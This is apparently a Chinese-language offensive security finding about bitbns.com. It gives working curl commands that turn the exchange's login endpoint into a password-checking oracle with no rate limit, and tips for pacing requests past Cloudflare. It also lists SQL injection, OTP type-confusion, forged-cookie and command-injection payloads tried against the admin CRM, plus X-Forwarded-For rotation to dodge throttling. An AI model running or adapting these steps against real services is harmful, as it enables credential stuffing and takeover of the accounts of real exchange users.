# bitbns.com /order/login/ 口令正确性 oracle + 应用层无限速

## 0. 一句话
未认证访问者可以对任意邮箱判定"这个口令对不对"：错口令与正确口令的响应在 `status` / `code` / `msg` 三个维度完全可分，且应用层没有账号级限速、没有锁定、没有验证码。只有 Cloudflare 边缘挑战这一层，脚本降速即可持续。

## 1. 前置
- 零账号、零 Cookie。
- **必须直连**：`curl -sk --noproxy '*'` 或 `requests.Session(); s.trust_env=False`。
  走本地/平台代理会改变出口 IP，且可能被中间件改写，导致假阴性。
- 被判定的账号若口令正确，第二步需要能收取该邮箱的 OTP 邮件才能完成登录（本条只负责"判定口令"这一步）。

## 2. 两态判据

| 条件 | 响应 |
|---|---|
| 口令错误 / 账号不存在 | `HTTP 200 [{"status":0,"code":"REF#9","msg":"Username or password mismatch"}]` |
| 口令正确 | `HTTP 200 [{"status":1,"msg":"Please submit OTP.","gfa_en":0}]` |

额外信息：正确口令响应带 `gfa_en`，未认证即可探知目标账号是否开启 2FA 类保护。

## 3. 复现命令

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://bitbns.com'

# 1) 取 _csrf 与 XSRF-TOKEN
curl -sk --noproxy '*' -A "$UA" -c cj.txt "$BASE/order/isLoggedIn/" -H 'Accept: application/json, text/plain, */*'
#    → 200 [{"status":0,"msg":"Not Logged in.","code":"REF#100"}]
CSRF=$(awk '/_csrf/{print $7}' cj.txt); XSRF=$(awk '/XSRF-TOKEN/{print $7}' cj.txt)

# 2) 口令错误基线
curl -sk --noproxy '*' -A "$UA" -b cj.txt -c cj.txt -X POST "$BASE/order/login/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "X-CSRF-Token: $CSRF" -H "xsrf-token: $(echo $XSRF | tr 'A-Z' 'a-z')" \
  --data 'name=<target>%40mailinator.com&pass=TotallyWrong000'
#    → [{"status":0,"code":"REF#9","msg":"Username or password mismatch"}]

# 3) 正确口令（自有账号）
curl -sk --noproxy '*' -A "$UA" -b cj.txt -c cj.txt -X POST "$BASE/order/login/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "X-CSRF-Token: $CSRF" -H "xsrf-token: $(echo $XSRF | tr 'A-Z' 'a-z')" \
  --data 'name=<self>%40mailinator.com&pass=<known-good-pass>'
#    → [{"status":1,"msg":"Please submit OTP.","gfa_en":0}]

# 4) 无限速验证：不存在的账号串行连发，观察响应头与锁定
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -A "$UA" -b cj.txt -D - -o - -X POST "$BASE/order/login/" \
    -H 'Content-Type: application/x-www-form-urlencoded' -H "X-CSRF-Token: $CSRF" \
    --data "name=zzq_rateprobe_$(date +%s)%40mailinator.com&pass=WrongPass${i}!" | tail -3
  sleep 2
done
#    → 全部 200 REF#9，无 X-Ratelimit-* / Retry-After
```

## 4. 关键注意事项

- **两个 CSRF 头都要带**：`X-CSRF-Token: <_csrf>`（cookie 里的 `_csrf` 值）与 `xsrf-token: <XSRF-TOKEN 的小写值>`。少带会出现与口令无关的失败，容易被误判成"oracle 不成立"。
- **429 要看响应体**：
  - `<!DOCTYPE html> ... "Just a moment..."` = Cloudflare 边缘挑战，非应用层限速，降速（≥2s）即可继续；
  - 应用层限速会回 JSON（例如统一拒绝文案），那才是真限速。
- 账号不存在的返回与口令错误同形（都是 REF#9）⇒ 本 oracle 只能回答"这个口令是否正确"，不能单凭一次响应判定账号是否存在（除非你只关心是否拿到 `status:1`）。

## 5. 同轮已穷尽的阴性面（借无限施压通道做完，别再重走）

在 admin.bitbns.com CRM（`/bitbns/crm/validateLogin.php?action=login`）侧，用「每发轮换 XFF 保证不进 SWW-0009 配额」的无限施压通道逐项实测，全部阴性：

1. `otp` 参数 SQLi 布尔对照（`' AND '1'='1` / `' AND '1'='2` / `' OR '1'='1` / `OR 1=1-- -`）→ 全部 `Invalid OTP`，无分叉、无时间差（0.25–0.67s）。
2. `password` 参数 SQLi（`' OR '1'='1` / `x' AND '1'='1` / `x' AND '1'='2`）→ 全部 `Invalid OTP`（OTP 校验先于口令校验，口令侧无 oracle）。
3. OTP 松散比较 / 类型变体 9 种（`0e1` / `0e12345` / `true` / `null` / `NULL` / 空格 / `%00` / `0x31` / `1e1`）→ 全部 `Invalid OTP`。
4. `otp` 数组化（`otp[]=000000` / `otp[a]=1` / `email[]`+`otp[]`）→ HTTP 500、响应体 0 字节（未捕获异常），不下发 session、不跳过 OTP。
5. 顺序绕过（先 `genOTP` 取 PHPSESSID 再 `login` 同 cookie）→ 仍 `Invalid OTP`；空 otp 亦同。
6. 伪造客户端 session cookie（`session=staff_id~expiry_ms`，staff_id 取 1/2/3/10/100/1000）→ 全部 302 回 login.php，服务端不采信。
7. CRM action 面枚举 25 个：除 `login` / `genOTP` 外全部 HTTP 200、len=0 空体；`otp.php` 返回 13B `404 NOT FOUND`。
8. XFF 值内嵌特殊字符（单双引号、`OR 1=1`、`SLEEP`、`UNION`、`;id`、`$(id)`）→ 一律被 Cloudflare 403 拦截（4556B 拦截页），未触达后端。
9. XFF `127.0.0.1` / `::1` / `10.0.0.1` / `192.168.1.1`、`X-Real-IP`、`True-Client-IP` → 仍 `Invalid OTP`，无 IP 可信绕过。
10. CRM `otp[]` 类型混淆只暴露 500 异常，不构成绕过（侧证入参无类型守卫）。

⇒ CRM 后台轴在原理层仍封死；本轮不产生新入口。本条的实质价值是"口令判定 oracle + 无限速"这个原语本身，以及上述阴性清单。

## 6. 关联
- `kb#28480` / finding 3019：admin.bitbns.com `/bitbns/crm/validateLogin.php` 的限速计数键 = 客户端可控 `X-Forwarded-For`（复测仍成立），可与本条叠加成双端无上限登录面。
- 检索词：bitbns、order/login、REF#9、Please submit OTP、gfa_en、password oracle、credential oracle、rate limit、X-Forwarded-For、SWW-0009、CRM validateLogin。